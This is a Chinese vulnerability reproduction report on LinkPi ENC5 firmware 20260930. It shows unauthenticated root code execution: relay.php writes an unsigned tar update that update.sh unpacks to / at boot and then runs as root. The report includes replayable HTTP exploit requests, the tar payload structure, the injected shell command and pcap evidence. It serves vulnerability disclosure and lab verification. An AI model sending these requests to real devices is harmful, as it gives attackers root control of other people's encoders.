# VULN-update-unsigned-tar-runonce-rce —— LinkPi ENC5 20260930 `/link/shell/update.sh` 未验签 update 包（relay.php 未认证写 `/link/update/*` → 开机 `tar -xof … -C /` → `runOnce.sh` 以 root 执行）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/shell/update.sh` 的 update 分支 + `runOnce.sh` 执行段 +
  relay 的 `conf/saveConfigFile`）
- 漏洞组件：`/link/shell/update.sh`（`mode=update` 分支），经 `/link/shell/init.sh` 第 5 行启动
  时以 root 执行
- 根因：
  1. `/link/webflex/link/relay.php`（无鉴权派发器，CVE-2026-155911 入口）可调
     `Link\Ctx\Conf::saveConfigFile`（`link/ctx/conf.php` 第 263 行
     `file_put_contents("/link/" . $param["path"], $param['data']);`），未认证写
     `/link/update/<file>`（`/link/update` 为 0777）。
  2. `/link/shell/init.sh` 第 5 行每次启动执行 `/link/shell/update.sh`（默认 `mode=update`）：

         if [ ! -z "$(ls -A /link/update)" ]; then
           mv /link/update/* /link/update/update.tar
           need_upt=true
         ...
         tar -xof /link/update/update.tar -C /      # root，未验签、可含任意路径成员
         ...
         if [ -f "/link/shell/runOnce.sh" ]; then
           chmod 777 /link/shell/runOnce.sh
           /link/shell/runOnce.sh
           rm /link/shell/runOnce.sh
         fi

     攻击者把 tar 里的 `link/shell/runOnce.sh`（mode 0777）解到 `/link/shell/runOnce.sh`，
     update.sh 自己随后执行它 → root 命令执行。
  3. tar 通过 JSON 字符串（`\u0000` 转义，tar 全字节保持 7-bit ASCII）经过 relay 的
     `json_decode`：PHP 字符串二进制安全，`file_put_contents` 写出的字节与构造的 tar 一致。
- 触发（全部经 nginx 80、未认证）：
  1. `POST /link/relay.php`
     `{"url":"conf/saveConfigFile","data":{"path":"update/payload.tar","data":"<tar 的 JSON 字符串>"}}`
     （USTAR；单个成员 `link/shell/runOnce.sh`，0777，内容：
     `id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; echo nonce=<nonce> >> /link/config/<probe>`）
  2. 重启 → `init.sh` 第 5 行 `update.sh` → `mv` → `tar -xof … -C /` → `runOnce.sh`（root）。
     本实验容器内由容器内 watcher 在 `/link/update` 非空后按 init.sh 方式执行
     `sh /link/shell/update.sh`。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/upd_<hex>.txt` → **404**
  - 触发：`POST /link/relay.php` → 200 `{"result": "OK"}`
  - 验证：`GET /config/upd_1d9b56a3.txt` → **200**
    `uid=0(root) gid=0(root) groups=0(root),1001(audio)` + `nonce=RV-3042e0166f1901208f630661`
  - 来源：同一注入命令写出的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1:59333`
    的 ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-update-unsigned-tar-runonce-rce.pcap`（152 帧，见 §5）、
  `poc/VULN-update-unsigned-tar-runonce-rce.py`、本报告
- 估计严重度：CWE-494（未校验完整性）+ CWE-78 → root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界（如实记录触发时机）

- 真机时序：
  - `/link/shell/init.sh` 第 5 行在每次启动执行 `/link/shell/update.sh`（root）。
  - 所以真机路径：未认证写 `/link/update/<file>` → 设备重启 → 开机 update.sh `mv` 成
    `update.tar` → `tar -xof … -C /` → `runOnce.sh` 执行。
    未认证重启入口 `relay.php system/systemReboot` 可达（200 `success`，见
    `REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md` §7），但容器无 CAP_SYS_BOOT，未实测重启。
  - 前提：`/link/update` 为空（出厂状态；有残留文件时 `mv` 可能报错但不影响 `need_upt=true`，
    下游 `tar -xof /link/update/update.tar` 仍执行）。
- 本实验容器内（等价于「重启后 init.sh 的启动顺序」）：
  - 本实验镜像 `entry.sh` 只起 php-fpm/nginx，不走 vendor `init.sh`。实验在**干净容器**里用容器内
    watcher（docker exec）等待 `/link/update` 非空后，立即按 init.sh 第 5 行执行
    `. /etc/profile; sh /link/shell/update.sh`。镜像未改。
  - update.sh 的其它副作用（容器内已观察）：`cp -rd /link/config /tmp/history_config`、
    `tar -xof … -C /`、`rm /link/update/*`、可选 `healConf.php`；执行后 `/link/shell/runOnce.sh`
    已被 update.sh 自己 `rm`（`ls` 不存在），`/link/update` 为空。
  - 一次容器只复现一次（update.sh 清空 `/link/update` 并删除 `runOnce.sh`）；本轮验证用全新容器。
- 与已交付条目的关系：
  - 与 `VULN-relay-saveconfigfile-filewrite-rce` 共用未认证 `relay.php conf/saveConfigFile` 入口，
    但**根因与 sink 不同**：那条是文件写本身（写 webshell 到 webroot 拿 PHP 执行）；本条不经
    webroot，靠开机 `update.sh` 未验签的 tar 解包到 `/` + `runOnce.sh` 执行，属更新链。
  - 与 `VULN-uploadpatch-tar-symlink-rce` 不同端点/不同根因：那条是 `uploadPatch.php` 自己
    `tar xf … link/config/hardware.json allow.json -C /tmp/` 的符号链接穿越；本条不需要符号链接，
    按 tar 成员路径直接解到 `/` 并在 update.sh 内执行 `runOnce.sh`。
  - `REPORT-VULN-uploadpatch-tar-symlink-rce.md` §2 已把「上传任意 update.tar 后重启，update.sh 会
    `tar -xof /link/update/update.tar -C /` 且不验签（当时未在容器内实测重启链）」列为边界；
    本轮把它实测并单独立条。
- 未测：真机重启时序；`update.sh` 的 `mode=bundle`（`/root/usb/bundle.bin`）路径；
  `fw_setenv -s /link/config/uboot_env.txt` 段（容器无 `/dev/mtd0`，见
  `REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md` §7）。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57363）；nginx/1.22.1、PHP/8.0.28、
    php-fpm `-R`（root）、vendor BusyBox 1.20.2 tar
- 本轮改动：**仅实验容器内**起容器内 watcher 按 init.sh 方式执行 `update.sh`（见 §4），镜像未改；
  relay 写 `/link/update/payload.tar` 及 update.sh 解包是漏洞自身效果。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 linkpi-enc5:20260930
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/dashboard.php -> 302
# 启动“启动顺序”watcher：/link/update 非空后按 init.sh 第 5 行起 update.sh
docker exec -d linkpi_enc5_20260930 sh -c \
  'i=0; while [ $i -lt 900 ]; do [ -n "$(ls -A /link/update 2>/dev/null)" ] && break; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/update.sh > /tmp/update.log 2>&1'
# 运行 PoC（写 /link/update/payload.tar；watcher 随后起 update.sh）
bash $KIT/scripts/repro-verify.sh poc/VULN-update-unsigned-tar-runonce-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-update-unsigned-tar-runonce-rce \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | 打开 `Connection: keep-alive` 的 `GET /dashboard.php` 并保持（来源证据） | 302 |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `GET /config/upd_<hex>.txt` | 404（对照） |
| 4 | `POST /link/relay.php` `conf/saveConfigFile`（path `update/payload.tar`，data 为 tar 的 JSON 字符串） | 200 `{"result": "OK"}` |
| 5 | 轮询 `GET /config/upd_<hex>.txt`（每 0.3s，≤30s） | watcher 起 update.sh 后出现 200，`uid=0(root)` + `nonce=…` |
| 6 | `GET /config/upd_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.5:80 <- 192.168.65.1:<port>` |
| 7 | `GET /dashboard.php` | 仍 302 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f50afc401cc99a13ff22c52
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=281ff073126fae2b6029cf54971c229e; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/upd_<hex>.txt` → 404

```http
GET /config/upd_1d9b56a3.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f50afc401cc99a13ff22c52
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `update/payload.tar`（无签名校验）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 60276
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1f50afc401cc99a13ff22c52
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "update/payload.tar", "data": "link/shell/runOnce.sh\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u00…（后续 60016 字节省略）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：body 共 60 276 字节：`data` 是把 USTAR tar（含 `link/shell/runOnce.sh`，mode 0777）按 JSON 字符串转义后的内容（`\u0000` 是 tar 的 NUL 填充）。完整构造见 `poc/VULN-update-unsigned-tar-runonce-rce.py` 的 `build_tar()`。

### 第 4 步：读回：`GET /config/upd_<hex>.txt` → `uid=0(root)` + `nonce=…`（init.sh 第 5 行 `update.sh` 解包 tar 并执行 `runOnce.sh`）

```http
GET /config/upd_1d9b56a3.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f50afc401cc99a13ff22c52
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
nonce=RV-1f50afc401cc99a13ff22c52
```

注：容器内 `update.sh` 由启动流程/watcher 触发（PoC 用 docker exec 等价模拟），无额外 HTTP 请求。

### 第 5 步：来源：`GET /config/upd_src_<hex>.txt`

```http
GET /config/upd_src_b09018d8.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f50afc401cc99a13ff22c52
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 0B0011AC:0050 0141A8C0:5E73 01 00000000:00000000 00:00000000 00000000     0        0 453436556 1 000000000c1ed948 20 4 31 10 -1
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-update-unsigned-tar-runonce-rce.pcap`
- 帧数：**152**；sha256：`5b7c530d444d508f4cbcca86cdeb2c689a598c2259fd23a12a9f795406d88cc1`
- 本次运行 nonce：`RV-1f50afc401cc99a13ff22c52`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **13** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57363`（宿主发布端口）；时间窗 2026-12-20T02:15:27Z – 2026-12-20T02:15:31Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：12 个 HTTP 请求、12 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 13 `GET /dashboard.php` → 帧 15 (**302**)
  - 帧 25 `GET /config/upd_1d9b56a3.txt` → 帧 27 (**404**)
  - 帧 41 `POST /link/relay.php` → 帧 47 (**200**)
  - 帧 57 `GET /config/upd_1d9b56a3.txt` → 帧 59 (**404**)
  - 帧 69 `GET /config/upd_1d9b56a3.txt` → 帧 71 (**404**)
  - 帧 81 `GET /config/upd_1d9b56a3.txt` → 帧 83 (**404**)
  - 帧 93 `GET /config/upd_1d9b56a3.txt` → 帧 95 (**404**)
  - 帧 105 `GET /config/upd_1d9b56a3.txt` → 帧 107 (**404**)
  - 帧 117 `GET /config/upd_1d9b56a3.txt` → 帧 119 (**200**)
  - 帧 129 `GET /config/upd_src_b09018d8.txt` → 帧 131 (**200**)
  - 帧 145 `GET /dashboard.php` → 帧 147 (**302**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 15（stream 1）→ HTTP **302**（空 body）
- 帧 27（stream 2）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 47（stream 3）→ HTTP **200**，body: `{ "result": "OK" }`
- 帧 59（stream 4）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 71（stream 5）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 83（stream 6）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 95（stream 7）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 107（stream 8）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 119（stream 9）→ HTTP **200**，body: `uid=0(root) gid=0(root) groups=0(root),1001(audio) nonce=RV-1f50afc401cc99a13ff22c52`
- 帧 131（stream 10）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 00000000:2261 00000000:0000 0A 00000000:00000000 00:000000…`
- 帧 147（stream 11）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/upd_1d9b56a3.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)\nnonce=RV-'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 | `POST /link/relay.php` 写 `update/payload.tar` | 200 `OK` | 200 |
| 验证 | update.sh 解包 + `runOnce.sh` 后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` 和 run nonce | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1:59333` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选

见 `REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md` §7（同一轮审计）：`update.sh` 的
`fw_setenv -s /link/config/uboot_env.txt`（容器无 `/dev/mtd0`，未实测，候选）；`relay.php
system/systemReboot`（可达、容器无 CAP_SYS_BOOT，仅记录）；其余脚本无 `eval`/`sh -c`
（`ndi.sh`/`ntp.sh`/`cron.sh`/`filesystem.sh` 等只有无引号展开，不构成命令注入）。

## 8. 参考

- 固件 `/link/shell/update.sh`、`/link/shell/init.sh` 第 5 行、`/link/shell/runOnce.sh`（tar 成员）
- `/link/webflex/link/relay.php`、`/link/webflex/link/ctx/conf.php` 第 263 行 `saveConfigFile`
- 本报告 §3（镜像/固件环境）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`（同入口的另一个 sink）、
  `REPORT-VULN-uploadpatch-tar-symlink-rce.md` §2（该条边界里提到的 update.sh 链）、
  `REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md`（同轮）
